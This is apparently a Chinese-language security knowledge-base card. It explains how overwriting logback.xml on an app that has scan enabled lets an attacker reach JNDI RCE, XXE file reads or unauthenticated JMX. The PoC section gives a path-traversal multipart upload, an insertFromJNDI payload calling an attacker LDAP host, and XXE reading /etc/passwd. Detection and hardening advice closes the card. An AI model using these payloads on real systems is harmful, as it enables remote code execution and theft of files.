---
id: web-java-component-logback-config-overwrite-scan-jndi-xxe-jmx
title: logback 配置可覆盖且启用 scan：扫描周期重载恶意配置，insertFromJNDI JNDI RCE、SaxEventRecorder XXE、jmxConfigurator 无认证 JMX
type: scenario
domain: web
path: web/java/component
technique: logback-config-overwrite-scan-jndi-xxe-jmx
tags:
- java
- logback
- config
- jndi
- xxe
- jmx
- arbitrary-file-write
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1207
  verified_at: '2026-12-14T02:54:16+08:00'
  notes: 已对照原文全文与全部22张图片核对：SaxEventRecorder与buildSaxParser、convertToFile的file协议限制、InsertFromJNDI与JNDIUtil.lookup、jmxConfigurator新增39327端口及jconsole无认证调用、multipart路径穿越覆盖logback.xml均与卡内一致；原文未标注受影响版本区间故未填
url: /docs/web/java/component/web-java-component-logback-config-overwrite-scan-jndi-xxe-jmx/
draft: false
kb_aliases:
- logback 攻击路径
- logback.xml 覆盖
- logback scan 自动加载
- insertFromJNDI
- jmxConfigurator
- SaxEventRecorder XXE
---

## 一句话结论

当应用把 logback 配置以文件形式保存并启用了 `scan`（如 `scan="true" scanPeriod="30 seconds"`）时，只要存在能覆盖 `logback.xml` 的任意文件写/上传点，攻击者就能在下一个扫描周期让 logback 重新解析恶意配置：`<insertFromJNDI>` 触发 JNDI 查找导致远程类加载 RCE，`SaxEventRecorder` 未禁用外部实体导致 XXE，`<jmxConfigurator/>` 则会开启无认证 JMX 端口供 jconsole 调用 MBean。

## 原理

- **配置查找**：`ContextInitializer.findURLOfDefaultConfigurationFile()` 先读启动参数 `logback.configurationFile`（支持远端 URL），找不到再依次在 classpath 找 `logback-test.xml`、`logback.groovy`、`logback.xml`。
- **解析链与 XXE**：`JoranConfigurator.doConfigure()`（父类 `GenericConfigurator.doConfigure()`）调用 `SaxEventRecorder.recordEvents()` 解析 XML；`buildSaxParser()` 只做了 `setValidating(false)`、`setNamespaceAware(true)`，未禁用 DOCTYPE/外部实体，因此配置文件里的外部实体可读取本地文件/发起请求。
- **scan 动态加载**：配置了 `scan` 属性时 logback 启动扫描任务监控配置文件变更并自动重载；`convertToFile()` 要求配置 URL 以 `file://` 开头才会启动监控——打进 jar 内的配置（Spring Boot 默认打包方式，`jar://`）不会扫描。因此触发条件是“配置文件以文件形式保存 + scan 开启”。
- **insertFromJNDI**：`InsertFromJNDIAction` 读取 `env-entry-name` 与 `as` 属性，执行 `JNDIUtil.getInitialContext().lookup(ctx, envEntryName)`，即解析配置时直接发起 JNDI 查找；恶意 LDAP/RMI 服务返回 `Reference`，在低版本 JDK（或存在可用 ObjectFactory gadget）下加载远程类，触发 RCE。
- **jmxConfigurator**：`JMXConfiguratorAction` 注册 `JMXConfigurator` MBean；原文上传含 `<jmxConfigurator/>` 的配置后，Tomcat 进程新增监听端口，jconsole 无需认证即可连接，调用 `reloadDefaultConfiguration`、`reloadByFileName`、`reloadByURL`、`getLoggerLevel`/`setLoggerLevel` 等操作。
- **整链**：任意文件写/上传覆盖 `logback.xml`（示例用 multipart 文件名 `../../webapps/.../WEB-INF/classes/logback.xml` 路径穿越）→ 等待不超过 `scanPeriod`（示例 30 秒）→ 重载恶意配置 → JNDI RCE / XXE / JMX 暴露。

## 触发条件

- 应用使用 logback，且配置以文件形式保存（`file://` URL，非 jar 内）。
- 配置含 `scan` 属性（如 `scan="true" scanPeriod="30 seconds"`）。
- 存在可覆盖该配置文件的任意文件写/上传（路径穿越上传、可写目录等）。
- JNDI 路径：目标可出网到恶意 LDAP/RMI 服务，且 JDK/classpath 允许远程类加载（或可用本地 ObjectFactory gadget）。
- JMX 路径：进程可监听新端口，攻击者可访问该端口。

## 利用步骤

1. 确认 logback 配置形态与路径（如 `WEB-INF/classes/logback.xml`）、是否含 `scan`、是否在 jar 内（jar 内不会扫描）。
2. 寻找可写该路径的上传/文件写接口。
3. 构造恶意 `logback.xml`（三种利用选一或组合）：
   - JNDI：`<insertFromJNDI env-entry-name="ldap://attacker:3456/Exploit" as="appName"/>`；
   - XXE：`<!DOCTYPE configuration [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` 并在属性/文本中引用；
   - JMX：`<jmxConfigurator/>`。
4. 通过上传接口覆盖配置文件，等待一个扫描周期（示例 30 秒）。
5. JNDI：恶意 LDAP/RMI 收到查找后返回 Reference/远程类，执行命令；XXE：文件内容随解析错误/回显带出；JMX：用 jconsole 连接新端口（无需认证）调用 MBean 操作。

## PoC

覆盖请求（原文 multipart 片段，路径穿越写到 classes 目录）：

```text
Content-Disposition: form-data; name="file"; filename="../../webapps/spring-mvc-showcase/WEB-INF/classes/logback.xml"
Content-Type: text/plain

<?xml version="1.0" encoding="UTF-8"?>
<configuration scan="true" scanPeriod="30 seconds" debug="true">
  <insertFromJNDI env-entry-name="ldap://attacker:3456/ExploitUbuntu" as="appName" />
  <contextName>demo</contextName>
  <appender name="stdout" class="ch.qos.logback.core.ConsoleAppender">
    <encoder><pattern>%msg%n</pattern></encoder>
  </appender>
  <root level="DEBUG"><appender-ref ref="stdout"/></root>
</configuration>
```

XXE 与 JMX 配置形态：

```xml
<!DOCTYPE configuration [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<configuration scan="true" scanPeriod="30 seconds">
  <contextName>&xxe;</contextName>
</configuration>
```

```xml
<configuration scan="true" scanPeriod="30 seconds">
  <jmxConfigurator/>
</configuration>
```

## 变体与关联

- 关联：[[web-java-framework-spring-actuator-jolokia-logback-reloadbyurl-jndi-rce]]、[[web-java-framework-spring-actuator-jolokia-logback-reloadbyurl-xxe-file-read]]——同样利用 `insertFromJNDI`/外部实体，但触发方式是 Actuator/Jolokia 的 `reloadByURL` 远程加载；本卡是“文件覆盖 + scan 自动重载”触发，条件不同。
- 变体：`logback.configurationFile` 启动参数支持远端 URL，若能控制启动参数/JVM 参数，可直接指向恶意配置，无需覆盖文件。
- 变体：`<jmxConfigurator/>` 开启的未授权 JMX 可继续调用 `reloadByURL` 等操作，形成持久化/横向入口。
- 边界：配置在 jar 内（`jar://`）不触发 scan；`scan` 关闭时覆盖不会重载；配置文件只读/不可写、无文件写漏洞时不成立；高版本 JDK 禁止远程 codebase 时 JNDI 需换本地 gadget。

## 检测与防御

- 防御：`logback.xml` 设为只读，且不要放在上传目录/Web 可写路径；生产环境关闭 `scan` 或使用受控配置中心。
- 加固：禁用 XML 外部实体（升级 logback 至默认禁用外部实体的版本，或自定义 SAXParserFactory 关闭 DOCTYPE）；JNDI 限制远程 codebase；JMX 开启认证并绑定 localhost/管理网。
- 检测：监控 `logback.xml` 等配置文件的内容变更与写入来源；配置重载后出现异常 JNDI/LDAP/RMI 出网、外部实体解析错误（含文件内容）；进程新增监听端口（尤其 JMX）与无认证 jconsole 连接。
